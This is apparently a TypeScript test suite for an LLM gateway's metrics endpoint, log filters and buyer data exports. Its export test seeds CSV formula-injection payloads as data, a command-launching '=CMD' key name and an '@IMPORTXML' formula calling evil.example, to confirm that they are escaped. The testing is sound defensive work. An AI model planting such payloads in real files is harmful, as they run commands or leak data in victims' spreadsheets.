import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { Hono } from 'hono';
import { afterEach, describe, expect, it } from 'vitest';
import { createApp } from '../server/app.js';
import { loadConfig } from '../server/config.js';
import {
  BuyerExportValidationError,
  escapeBuyerCsvCell,
  exportBuyerLedger,
  exportBuyerLogs,
  registerBuyerExportRoutes,
} from '../server/core/buyer-export.js';
import { RuntimeState } from '../server/core/runtime-state.js';
import { hashPassword } from '../server/db/crypto.js';
import { IdentityRepository } from '../server/db/identity-repo.js';
import { FlashRepository } from '../server/db/repositories.js';
import { FlashDatabase, LATEST_SCHEMA_VERSION } from '../server/db/sqlite.js';
import { SESSION_COOKIE_NAME } from '../server/routes/auth.js';
import {
  createMetricsRoutes,
  escapePromLabelValue,
} from '../server/routes/metrics.js';

const tempDirs: string[] = [];
const openDbs: FlashDatabase[] = [];

function createTestHarness(opts?: { withAdminPassword?: boolean }) {
  const withAdminPassword = opts?.withAdminPassword ?? true;
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'flash-v014-m3-'));
  tempDirs.push(dir);

  const config = loadConfig({
    dataDir: dir,
    ...(withAdminPassword
      ? { envAdminPassword: 'OperatorTestPassword!2026' }
      : {}),
    allowInProcessLoopback: true,
  });
  const db = new FlashDatabase(config.dbPath);
  openDbs.push(db);
  const repo = new FlashRepository(db, config.secret);
  const identity = new IdentityRepository(db);
  const runtime = new RuntimeState(db);

  const app = new Hono();
  app.route(
    '/metrics',
    createMetricsRoutes({ config, db, repo, runtime, identity }),
  );
  const buyerExportSub = registerBuyerExportRoutes(new Hono(), {
    db,
    repo,
    identity,
  });
  app.route('/api/me', buyerExportSub);
  app.route(
    '/',
    createApp({
      config,
      db,
      repo,
      identity,
      runtime,
      startedAt: Date.now() - 5_000,
    }),
  );

  const adminUser = identity.getUserByUsername('admin')!;
  const { rawToken: adminToken } = identity.createSession({
    userId: adminUser.id,
  });
  const adminCookie = `${SESSION_COOKIE_NAME}=${adminToken}`;

  return {
    dir,
    config,
    db,
    repo,
    identity,
    runtime,
    app,
    adminUser,
    adminToken,
    adminCookie,
  };
}

afterEach(() => {
  while (openDbs.length > 0) {
    try {
      openDbs.pop()!.close();
    } catch {
      // ignore
    }
  }
  while (tempDirs.length > 0) {
    fs.rmSync(tempDirs.pop()!, { recursive: true, force: true });
  }
});

describe('v0.14.0 M3: Prometheus /metrics, Multi-Dim Log Filtering & Buyer Self-Service Export', () => {
  it('1. GET /metrics enforces metricsEnabled gate, timing-safe Bearer & operator session auth, blocks buyer cookies, and renders OpenMetrics gauges', async () => {
    const env = createTestHarness({ withAdminPassword: true });

    // Create a buyer user & session cookie
    const buyerWallet = env.repo.createMember({
      name: 'buyer-m3-wallet',
      totalCostLimitCny: 100,
    });
    const buyer = await env.identity.createUser({
      username: 'buyer_metrics_probe',
      displayName: 'Buyer Probe',
      passwordHash: await hashPassword('BuyerPass!123'),
      role: 'user',
      walletMemberId: buyerWallet.id,
    });
    const { rawToken: buyerTok } = env.identity.createSession({
      userId: buyer.id,
    });
    const buyerCookie = `${SESSION_COOKIE_NAME}=${buyerTok}`;

    // (a) Disabled by default -> 404 even with operator cookie or Bearer header
    expect(env.db.getSystemSettings().observability.metricsEnabled).toBe(false);
    const disabledAnon = await env.app.request('http://127.0.0.1/metrics');
    expect(disabledAnon.status).toBe(404);
    const disabledOp = await env.app.request('http://127.0.0.1/metrics', {
      headers: { cookie: env.adminCookie },
    });
    expect(disabledOp.status).toBe(404);

    // (b) Enable /metrics with Bearer token
    const promToken = 'fs-prom-secret-token-v014-xyz987';
    env.db.updateSystemSettings({
      observability: {
        metricsEnabled: true,
        metricsBearerToken: promToken,
      },
    });

    // Missing token & no cookie -> 401 + WWW-Authenticate
    const missingAuth = await env.app.request('http://127.0.0.1/metrics');
    expect(missingAuth.status).toBe(401);
    expect(missingAuth.headers.get('www-authenticate')).toBe(
      'Bearer realm="flash-studio-metrics"',
    );

    // Wrong token (same length & different length) -> 401
    const wrongToken1 = await env.app.request('http://127.0.0.1/metrics', {
      headers: { authorization: 'Bearer wrong-token' },
    });
    expect(wrongToken1.status).toBe(401);

    const wrongTokenSameLen = await env.app.request(
      'http://127.0.0.1/metrics',
      {
        headers: {
          authorization: 'Bearer fs-prom-secret-token-v014-xyz988',
        },
      },
    );
    expect(wrongTokenSameLen.status).toBe(401);

    // Non-operator buyer cookie -> 403 Forbidden (must never access /metrics!)
    const buyerAttempt = await env.app.request('http://127.0.0.1/metrics', {
      headers: { cookie: buyerCookie },
    });
    expect(buyerAttempt.status).toBe(403);

    // Seed channels, key pool state, cooldown, concurrency, sticky session & 24h request logs
    const chPool = env.repo.createChannel({
      name: 'Secret Pool Channel "Quote"\nLine',
      providerPreset: 'deepseek-official',
      baseUrl: 'https://api.deepseek.com',
      apiKeys: ['sk-secret-alpha-111', 'sk-secret-beta-222', 'sk-secret-gamma-333'],
      upstreamModel: 'deepseek-chat',
      protocols: ['openai-chat'],
      sourceType: 'official_payg',
      tier: 1,
      maxConcurrency: 10,
      enabled: true,
    });
    const chQuarantined = env.repo.createChannel({
      name: 'Quarantined Relay',
      providerPreset: 'custom',
      baseUrl: 'https://relay.example.com/v1',
      apiKey: 'sk-relay-quarantine-999',
      upstreamModel: 'claude-sonnet-4-5',
      protocols: ['anthropic'],
      sourceType: 'subscription_relay',
      tier: 2,
      enabled: true,
    });
    env.repo.quarantineChannel(chQuarantined.id, 'probe failure');

    // Cool 1 of the 3 pooled keys on chPool, acquire 1 active concurrency slot, cool chQuarantined, add 2 sticky sessions
    env.runtime.keyPool.markKeyFailure(chPool.id, 1, 3, 429, 60_000);
    expect(env.runtime.tryAcquire(chPool.id, 10)).toBe(true);
    env.runtime.markFailure(chQuarantined.id, {
      statusCode: 503,
      error: 'upstream overloaded',
    });
    env.runtime.setStickyChannel('fp_sess_1', chPool.id, 600);
    env.runtime.setStickyChannel('fp_sess_2', chPool.id, 600);

    const buyerKey = env.repo.createApiKey({
      name: 'metrics-traffic-key',
      memberId: buyerWallet.id,
      ownerUserId: buyer.id,
    });
    env.repo.insertRequestLog({
      apiKeyId: buyerKey.record.id,
      channelId: chPool.id,
      clientProtocol: 'openai-chat',
      upstreamProtocol: 'openai-chat',
      translated: false,
      requestModel: 'deepseek-v4.1-flash',
      upstreamModel: 'deepseek-chat',
      stream: true,
      statusCode: 200,
      outcome: 'success',
      attempts: 1,
      stickyHit: true,
      ttftMs: 120,
      durationMs: 450,
      inputTokens: 1200,
      cacheReadTokens: 800,
      cacheWriteTokens: 0,
      outputTokens: 350,
      costCny: 0.025,
    });

    // (c) Valid Bearer token -> 200 with Prometheus 0.0.4 exposition
    const okBearer = await env.app.request('http://127.0.0.1/metrics', {
      headers: { authorization: `Bearer ${promToken}` },
    });
    expect(okBearer.status).toBe(200);
    expect(okBearer.headers.get('content-type')).toBe(
      'text/plain; version=0.0.4; charset=utf-8',
    );
    expect(okBearer.headers.get('cache-control')).toBe('no-store');
    const text = await okBearer.text();

    expect(text).toContain('# HELP flash_studio_info');
    expect(text).toContain('# TYPE flash_studio_info gauge');
    expect(text).toContain(`schema_version="${LATEST_SCHEMA_VERSION}"} 1`);
    expect(text).toContain('# TYPE flash_studio_up gauge\nflash_studio_up 1');
    expect(text).toContain(
      'flash_studio_channels_total{enabled="true",health_status="healthy",source_type="official_payg"} 1',
    );
    expect(text).toContain(
      'flash_studio_channels_total{enabled="true",health_status="quarantined",source_type="subscription_relay"} 1',
    );
    expect(text).toContain(
      `flash_studio_channel_in_cooldown{channel_id="${chPool.id}",tier="1",source_type="official_payg"} 0`,
    );
    expect(text).toContain(
      `flash_studio_channel_in_cooldown{channel_id="${chQuarantined.id}",tier="2",source_type="subscription_relay"} 1`,
    );
    expect(text).toContain(
      `flash_studio_channel_active_concurrency{channel_id="${chPool.id}"} 1`,
    );
    expect(text).toContain(
      `flash_studio_channel_key_pool_keys{channel_id="${chPool.id}",state="healthy"} 2`,
    );
    expect(text).toContain(
      `flash_studio_channel_key_pool_keys{channel_id="${chPool.id}",state="cooled"} 1`,
    );
    expect(text).toContain(
      'flash_studio_requests_24h_total{outcome="success",client_protocol="openai-chat"} 1',
    );
    expect(text).toContain(
      'flash_studio_tokens_24h_total{direction="input"} 1200',
    );
    expect(text).toContain(
      'flash_studio_tokens_24h_total{direction="output"} 350',
    );
    expect(text).toContain(
      'flash_studio_tokens_24h_total{direction="cache_read"} 800',
    );
    expect(text).toContain('flash_studio_cost_cny_24h_total 0.025');
    expect(text).toContain('flash_studio_sticky_sessions_active 2');

    // Zero secret or arbitrary channel-name leakage in /metrics
    expect(text).not.toContain('sk-secret-alpha-111');
    expect(text).not.toContain('sk-relay-quarantine-999');
    expect(text).not.toContain('Secret Pool Channel');

    // (d) Authenticated operator cookie (without Bearer header) -> 200
    const okCookie = await env.app.request('http://127.0.0.1/metrics', {
      headers: { cookie: env.adminCookie },
    });
    expect(okCookie.status).toBe(200);
    expect(await okCookie.text()).toContain('flash_studio_up 1');

    // (e) Passwordless loopback bypass vs remote / wrong-token rejection
    const localEnv = createTestHarness({ withAdminPassword: false });
    localEnv.db.updateSystemSettings({
      observability: { metricsEnabled: true, metricsBearerToken: 'tok-local' },
    });
    const loopbackNoToken = await localEnv.app.request(
      'http://127.0.0.1/metrics',
    );
    expect(loopbackNoToken.status).toBe(200);

    const loopbackBadBearer = await localEnv.app.request(
      'http://127.0.0.1/metrics',
      { headers: { authorization: 'Bearer wrong' } },
    );
    expect(loopbackBadBearer.status).toBe(401);

    const remoteNoToken = await localEnv.app.request(
      'http://127.0.0.1/metrics',
      { headers: { 'x-forwarded-for': '203.0.113.77' } },
    );
    expect(remoteNoToken.status).toBe(401);

    // Label escaping helper unit check
    expect(escapePromLabelValue('a\\b"c\nd')).toBe('a\\\\b\\"c\\nd');
  });

  it('2. multi-dimensional log filters (model, statusGroup, minDurationMs, untilMs) work on /api/logs and queryUserRequestLogs without upstream_model oracle leak', async () => {
    const env = createTestHarness({ withAdminPassword: true });

    const wallet = env.repo.createMember({
      name: 'filter-wallet',
      totalCostLimitCny: 200,
    });
    const buyer = await env.identity.createUser({
      username: 'filter_buyer',
      passwordHash: await hashPassword('FilterPass!123'),
      role: 'user',
      walletMemberId: wallet.id,
    });
    const buyerKey = env.repo.createApiKey({
      name: 'filter-key',
      memberId: wallet.id,
      ownerUserId: buyer.id,
    });
    const ch = env.repo.createChannel({
      name: 'Private Upstream Node',
      providerPreset: 'custom',
      baseUrl: 'https://upstream.example.com/v1',
      apiKey: 'sk-upstream',
      upstreamModel: 'secret-internal-qwen-72b',
      protocols: ['openai-chat'],
    });

    const baseTs = 1_760_000_000_000;
    const samples = [
      {
        id: 'req_m3_200_fast',
        createdAt: baseTs + 1_000,
        requestModel: 'deepseek-v4.1-flash',
        upstreamModel: 'secret-internal-qwen-72b',
        statusCode: 200,
        outcome: 'success' as const,
        durationMs: 180,
      },
      {
        id: 'req_m3_200_slow',
        createdAt: baseTs + 5_000,
        requestModel: 'claude-sonnet-4-5',
        upstreamModel: 'anthropic/claude-sonnet-4.5',
        statusCode: 200,
        outcome: 'success' as const,
        durationMs: 4_200,
      },
      {
        id: 'req_m3_400',
        createdAt: baseTs + 10_000,
        requestModel: 'gpt-4o_mini%special',
        upstreamModel: 'gpt-4o-mini',
        statusCode: 400,
        outcome: 'error' as const,
        durationMs: 90,
      },
      {
        id: 'req_m3_429',
        createdAt: baseTs + 15_000,
        requestModel: 'gemini-2.5-pro',
        upstreamModel: 'models/gemini-2.5-pro',
        statusCode: 429,
        outcome: 'error' as const,
        durationMs: 650,
      },
      {
        id: 'req_m3_502_slow',
        createdAt: baseTs + 20_000,
        requestModel: 'deepseek-r1',
        upstreamModel: 'deepseek-reasoner',
        statusCode: 502,
        outcome: 'error' as const,
        durationMs: 6_800,
      },
    ];

    for (const s of samples) {
      env.repo.insertRequestLog({
        id: s.id,
        apiKeyId: buyerKey.record.id,
        channelId: ch.id,
        clientProtocol: 'openai-chat',
        upstreamProtocol: 'openai-chat',
        translated: false,
        requestModel: s.requestModel,
        upstreamModel: s.upstreamModel,
        stream: false,
        statusCode: s.statusCode,
        outcome: s.outcome,
        attempts: 1,
        stickyHit: false,
        ttftMs: 50,
        durationMs: s.durationMs,
        inputTokens: 100,
        cacheReadTokens: 0,
        cacheWriteTokens: 0,
        outputTokens: 20,
        costCny: s.statusCode === 200 ? 0.01 : 0,
      });
      env.db.raw
        .prepare('UPDATE request_logs SET created_at = ? WHERE id = ?')
        .run(s.createdAt, s.id);
    }

    const getAdminLogs = async (qs: string) => {
      const res = await env.app.request(`http://127.0.0.1/api/logs?${qs}`, {
        headers: { cookie: env.adminCookie },
      });
      return { status: res.status, json: (await res.json()) as { total: number; items: Array<{ id: string }> } };
    };

    // Invalid statusGroup -> 400 invalid_request on both /api/logs and /api/logs/export.csv
    const badGroup = await getAdminLogs('statusGroup=3xx');
    expect(badGroup.status).toBe(400);
    expect((badGroup.json as unknown as { error: string }).error).toBe(
      'invalid_request',
    );
    const badCsvGroup = await env.app.request(
      'http://127.0.0.1/api/logs/export.csv?statusGroup=invalid',
      { headers: { cookie: env.adminCookie } },
    );
    expect(badCsvGroup.status).toBe(400);

    // statusGroup filters on /api/logs
    expect((await getAdminLogs('statusGroup=2xx')).json.items.map((i) => i.id)).toEqual([
      'req_m3_200_slow',
      'req_m3_200_fast',
    ]);
    expect((await getAdminLogs('statusGroup=4xx')).json.items.map((i) => i.id)).toEqual([
      'req_m3_429',
      'req_m3_400',
    ]);
    expect((await getAdminLogs('statusGroup=429')).json.items.map((i) => i.id)).toEqual([
      'req_m3_429',
    ]);
    expect((await getAdminLogs('statusGroup=5xx')).json.items.map((i) => i.id)).toEqual([
      'req_m3_502_slow',
    ]);

    // minDurationMs filter
    expect((await getAdminLogs('minDurationMs=3000')).json.items.map((i) => i.id)).toEqual([
      'req_m3_502_slow',
      'req_m3_200_slow',
    ]);

    // sinceMs + untilMs window filter
    expect(
      (
        await getAdminLogs(
          `sinceMs=${baseTs + 4_000}&untilMs=${baseTs + 16_000}`,
        )
      ).json.items.map((i) => i.id),
    ).toEqual(['req_m3_429', 'req_m3_400', 'req_m3_200_slow']);

    // Operator model filter matches BOTH request_model and upstream_model (case-insensitive)
    expect(
      (await getAdminLogs('model=SECRET-INTERNAL-QWEN')).json.items.map(
        (i) => i.id,
      ),
    ).toEqual(['req_m3_200_fast']);

    // LIKE wildcard escaping: '%' only matches literal '%' in 'gpt-4o_mini%special', NOT all 5 rows!
    expect(
      (await getAdminLogs(`model=${encodeURIComponent('%')}`)).json.items.map(
        (i) => i.id,
      ),
    ).toEqual(['req_m3_400']);

    // Buyer queryUserRequestLogs: matches request_model, NEVER private upstream_model!
    const buyerProbePrivate = env.repo.queryUserRequestLogs(buyer.id, {
      model: 'secret-internal-qwen',
    });
    expect(buyerProbePrivate.total).toBe(0);
    expect(buyerProbePrivate.items).toEqual([]);

    const buyerPublicMatch = env.repo.queryUserRequestLogs(buyer.id, {
      model: 'CLAUDE-SONNET',
      statusGroup: '2xx',
      minDurationMs: 2000,
    });
    expect(buyerPublicMatch.total).toBe(1);
    expect(buyerPublicMatch.items[0]!.id).toBe('req_m3_200_slow');

    const buyerWindowMatch = env.repo.queryUserRequestLogs(buyer.id, {
      sinceMs: baseTs + 9_000,
      untilMs: baseTs + 16_000,
      statusGroup: '429',
    });
    expect(buyerWindowMatch.total).toBe(1);
    expect(buyerWindowMatch.items[0]!.id).toBe('req_m3_429');
  });

  it('3. buyer CSV & JSON exports enforce UTF-8 BOM, formula-injection escaping, zero private channel leak, and strict shared-wallet isolation', async () => {
    const env = createTestHarness({ withAdminPassword: true });
    env.db.updateSystemSettings({
      credits: { unitName: '闪电豆', perCny: 200 },
    });

    // Shared team wallet bound to BOTH Alice and Bob
    const sharedTeamWallet = env.repo.createMember({
      name: 'shared-team-wallet',
      totalCostLimitCny: 500,
      enforceTotalCostLimit: true,
    });
    env.repo.creditWalletInTransaction({
      memberId: sharedTeamWallet.id,
      creditCny: 100,
      actorUserId: env.adminUser.id,
      note: '=SUM(1,2) team topup',
      now: Date.now() - 10_000,
    });

    const alice = await env.identity.createUser({
      username: 'alice_team',
      displayName: 'Alice',
      passwordHash: await hashPassword('AlicePass!123'),
      role: 'user',
      walletMemberId: sharedTeamWallet.id,
    });
    const bob = await env.identity.createUser({
      username: 'bob_team',
      displayName: 'Bob',
      passwordHash: await hashPassword('BobPass!123'),
      role: 'user',
      walletMemberId: sharedTeamWallet.id,
    });

    const { rawToken: aliceTok } = env.identity.createSession({
      userId: alice.id,
    });
    const aliceCookie = `${SESSION_COOKIE_NAME}=${aliceTok}`;
    const { rawToken: bobTok } = env.identity.createSession({
      userId: bob.id,
    });
    const bobCookie = `${SESSION_COOKIE_NAME}=${bobTok}`;

    const secretMerchantOwner = await env.identity.createUser({
      username: 'secret_mch_owner',
      passwordHash: await hashPassword('MchPass!123'),
      role: 'user',
    });
    const secretMerchant = env.identity.createMerchant({
      ownerUserId: secretMerchantOwner.id,
      name: 'TopSecretUpstreamMerchant',
      requiredDepositCny: 0,
    });
    env.repo.invalidateCaches();

    const secretChannel = env.repo.createChannel({
      name: 'Hidden-Supplier-Channel-Node7',
      providerPreset: 'custom',
      baseUrl: 'https://hidden-supplier.example.com/v1',
      apiKey: 'sk-hidden-supplier-key',
      upstreamModel: 'hidden-upstream-v9',
      protocols: ['openai-chat'],
      ownerMerchantId: secretMerchant.id,
      visibility: 'public',
      sourceType: 'official_payg',
    });

    // Alice's key name contains classic CSV formula injection payload!
    const aliceKey = env.repo.createApiKey({
      name: "=CMD|' /C calc'!A0",
      memberId: sharedTeamWallet.id,
      ownerUserId: alice.id,
    });
    const bobKey = env.repo.createApiKey({
      name: 'Bob Workstation',
      memberId: sharedTeamWallet.id,
      ownerUserId: bob.id,
    });

    const aliceReqId = env.repo.insertRequestLog({
      id: 'req_alice_shared_1',
      apiKeyId: aliceKey.record.id,
      channelId: secretChannel.id,
      clientProtocol: 'openai-chat',
      upstreamProtocol: 'openai-chat',
      translated: false,
      requestModel: '@IMPORTXML("http://evil.example","//a")',
      upstreamModel: 'hidden-upstream-v9',
      stream: true,
      statusCode: 200,
      outcome: 'success',
      attempts: 1,
      stickyHit: false,
      ttftMs: 95,
      durationMs: 320,
      inputTokens: 500,
      cacheReadTokens: 100,
      cacheWriteTokens: 0,
      outputTokens: 150,
      costCny: 0.035,
      errorSummary: '',
      attemptTrace: [
        {
          attempt: 1,
          channelId: secretChannel.id,
          channelName: secretChannel.name,
          upstreamProtocol: 'openai-chat',
          upstreamModel: 'hidden-upstream-v9',
          statusCode: 200,
          latencyMs: 320,
          ok: true,
          error: '',
        },
      ],
    });

    const bobReqId = env.repo.insertRequestLog({
      id: 'req_bob_shared_1',
      apiKeyId: bobKey.record.id,
      channelId: secretChannel.id,
      clientProtocol: 'openai-chat',
      upstreamProtocol: 'openai-chat',
      translated: false,
      requestModel: 'deepseek-v4.1-flash',
      upstreamModel: 'hidden-upstream-v9',
      stream: false,
      statusCode: 200,
      outcome: 'success',
      attempts: 1,
      stickyHit: false,
      ttftMs: 80,
      durationMs: 210,
      inputTokens: 400,
      cacheReadTokens: 0,
      cacheWriteTokens: 0,
      outputTokens: 100,
      costCny: 0.08,
    });

    // Unauthenticated export requests -> 401
    expect(
      (await env.app.request('http://127.0.0.1/api/me/logs/export')).status,
    ).toBe(401);
    expect(
      (await env.app.request('http://127.0.0.1/api/me/ledger/export')).status,
    ).toBe(401);

    // (a) Alice CSV log export via HTTP route: check raw UTF-8 BOM [0xef, 0xbb, 0xbf], formula escaping & zero private leak
    const aliceLogsCsvRes = await env.app.request(
      'http://127.0.0.1/api/me/logs/export?format=csv',
      { headers: { cookie: aliceCookie } },
    );
    expect(aliceLogsCsvRes.status).toBe(200);
    expect(aliceLogsCsvRes.headers.get('content-type')).toBe(
      'text/csv; charset=utf-8',
    );
    expect(aliceLogsCsvRes.headers.get('content-disposition')).toContain(
      'attachment; filename="flash-studio-my-logs-',
    );

    const rawLogCsvBytes = new Uint8Array(await aliceLogsCsvRes.arrayBuffer());
    expect(Array.from(rawLogCsvBytes.slice(0, 3))).toEqual([0xef, 0xbb, 0xbf]);
    const aliceLogsCsvText = Buffer.from(rawLogCsvBytes).toString('utf8');

    // Formula payloads prefixed with single quote
    expect(aliceLogsCsvText).toContain("'=CMD|' /C calc'!A0");
    expect(aliceLogsCsvText).toContain(
      '"\'@IMPORTXML(""http://evil.example"",""//a"")"',
    );
    // Credits column (0.035 * 200 = 7 闪电豆)
    expect(aliceLogsCsvText).toContain('实扣积分(闪电豆)');
    expect(aliceLogsCsvText).toContain(',0.035,7,');
    // Strictly isolated from Bob & zero internal channel/merchant/upstreamModel leaks
    expect(aliceLogsCsvText).toContain(aliceReqId);
    expect(aliceLogsCsvText).not.toContain(bobReqId);
    expect(aliceLogsCsvText).not.toContain('Hidden-Supplier-Channel-Node7');
    expect(aliceLogsCsvText).not.toContain(secretChannel.id);
    expect(aliceLogsCsvText).not.toContain('hidden-upstream-v9');
    expect(aliceLogsCsvText).not.toContain('TopSecretUpstreamMerchant');
    expect(aliceLogsCsvText).not.toContain(secretMerchant.id);

    // (b) Alice JSON log export: verify desensitized structure & creditsCost
    const aliceLogsJson = JSON.parse(
      exportBuyerLogs({
        repo: env.repo,
        db: env.db,
        userId: alice.id,
        format: 'json',
        filters: { limit: 99_999 },
      }).body,
    ) as {
      exportedAt: string;
      total: number;
      creditsUnit: string;
      items: Array<Record<string, unknown>>;
    };
    expect(aliceLogsJson.total).toBe(1);
    expect(aliceLogsJson.creditsUnit).toBe('闪电豆');
    expect(aliceLogsJson.items[0]!.id).toBe(aliceReqId);
    expect(aliceLogsJson.items[0]!.costCny).toBe(0.035);
    expect(aliceLogsJson.items[0]!.creditsCost).toBe(7);
    expect(aliceLogsJson.items[0]!.channelId).toBeUndefined();
    expect(aliceLogsJson.items[0]!.channelName).toBeUndefined();
    expect(aliceLogsJson.items[0]!.upstreamModel).toBeUndefined();
    expect(aliceLogsJson.items[0]!.merchantId).toBeUndefined();
    expect(aliceLogsJson.items[0]!.attemptTrace).toBeUndefined();

    // (c) Shared-wallet Ledger Isolation: Alice vs Bob on sharedTeamWallet!
    const aliceLedgerJsonRes = await env.app.request(
      'http://127.0.0.1/api/me/ledger/export?format=json',
      { headers: { cookie: aliceCookie } },
    );
    expect(aliceLedgerJsonRes.status).toBe(200);
    const aliceLedgerJson = (await aliceLedgerJsonRes.json()) as {
      exportedAt: string;
      total: number;
      creditsUnit: string;
      items: Array<{
        requestId: string | null;
        kind: string;
        amountCny: number;
        creditsAmount: number;
        merchantId: string | null;
        merchantName: string | null;
        note: string;
      }>;
    };
    expect(aliceLedgerJson.creditsUnit).toBe('闪电豆');
    expect(aliceLedgerJson.total).toBe(3); // initial wallet adjust + topup adjust + Alice's usage_charge (NEVER Bob's usage_charge!)
    expect(
      aliceLedgerJson.items.filter((e) => e.kind === 'usage_charge').length,
    ).toBe(1);
    expect(
      aliceLedgerJson.items.some((e) => e.requestId === aliceReqId),
    ).toBe(true);
    expect(
      aliceLedgerJson.items.some((e) => e.requestId === bobReqId),
    ).toBe(false);
    const aliceChargeEntry = aliceLedgerJson.items.find(
      (e) => e.requestId === aliceReqId,
    )!;
    expect(aliceChargeEntry.amountCny).toBe(-0.035);
    expect(aliceChargeEntry.creditsAmount).toBe(-7);
    expect(aliceChargeEntry.merchantId).toBeNull();
    expect(aliceChargeEntry.merchantName).toBeNull();

    // Bob's ledger export sees Bob's usage_charge + wallet adjust, NEVER Alice's usage_charge!
    const bobLedgerJsonRes = await env.app.request(
      'http://127.0.0.1/api/me/ledger/export?format=json',
      { headers: { cookie: bobCookie } },
    );
    expect(bobLedgerJsonRes.status).toBe(200);
    const bobLedgerJson = (await bobLedgerJsonRes.json()) as {
      total: number;
      items: Array<{ requestId: string | null; amountCny: number; creditsAmount: number }>;
    };
    expect(bobLedgerJson.total).toBe(3); // initial wallet adjust + topup adjust + Bob's usage_charge (NEVER Alice's usage_charge!)
    expect(bobLedgerJson.items.some((e) => e.requestId === bobReqId)).toBe(true);
    expect(bobLedgerJson.items.some((e) => e.requestId === aliceReqId)).toBe(
      false,
    );

    // (d) Alice Ledger CSV export: UTF-8 BOM + negative numeric columns NOT mangled + formula note escaped
    const aliceLedgerCsvRes = await env.app.request(
      'http://127.0.0.1/api/me/ledger/export?format=csv',
      { headers: { cookie: aliceCookie } },
    );
    expect(aliceLedgerCsvRes.status).toBe(200);
    const rawLedgerBytes = new Uint8Array(
      await aliceLedgerCsvRes.arrayBuffer(),
    );
    expect(Array.from(rawLedgerBytes.slice(0, 3))).toEqual([0xef, 0xbb, 0xbf]);
    const aliceLedgerCsv = Buffer.from(rawLedgerBytes).toString('utf8');
    // Negative numeric columns (-0.035 and -7) stay clean numbers without leading quote
    expect(aliceLedgerCsv).toContain(',usage_charge,-0.035,-7,');
    // Formula note '=SUM(1,2) team topup' is escaped and quoted due to comma
    expect(aliceLedgerCsv).toContain('"\'=SUM(1,2) team topup"');
    expect(aliceLedgerCsv).not.toContain(bobReqId);

    // Direct cell-escape unit checks across all 6 dangerous prefixes (=, +, -, @, \t, \r) vs negative numbers
    expect(escapeBuyerCsvCell(-12.34)).toBe('-12.34');
    expect(escapeBuyerCsvCell('-12.34')).toBe("'-12.34");
    expect(escapeBuyerCsvCell('+1+1')).toBe("'+1+1");
    expect(escapeBuyerCsvCell('@SUM(A1)')).toBe("'@SUM(A1)");
    expect(escapeBuyerCsvCell('\t=1')).toBe("'\t=1");
    expect(escapeBuyerCsvCell('\r=1')).toBe('"\'\r=1"');

    // (e) Validation errors -> BuyerExportValidationError / HTTP 400
    expect(() =>
      exportBuyerLedger({
        db: env.db,
        identity: env.identity,
        userId: alice.id,
        format: 'json',
        filters: { kind: 'invalid_ledger_kind' },
      }),
    ).toThrow(BuyerExportValidationError);

    const badKindHttp = await env.app.request(
      'http://127.0.0.1/api/me/ledger/export?kind=invalid_ledger_kind',
      { headers: { cookie: aliceCookie } },
    );
    expect(badKindHttp.status).toBe(400);

    const badFormatHttp = await env.app.request(
      'http://127.0.0.1/api/me/logs/export?format=xml',
      { headers: { cookie: aliceCookie } },
    );
    expect(badFormatHttp.status).toBe(400);
  });
});
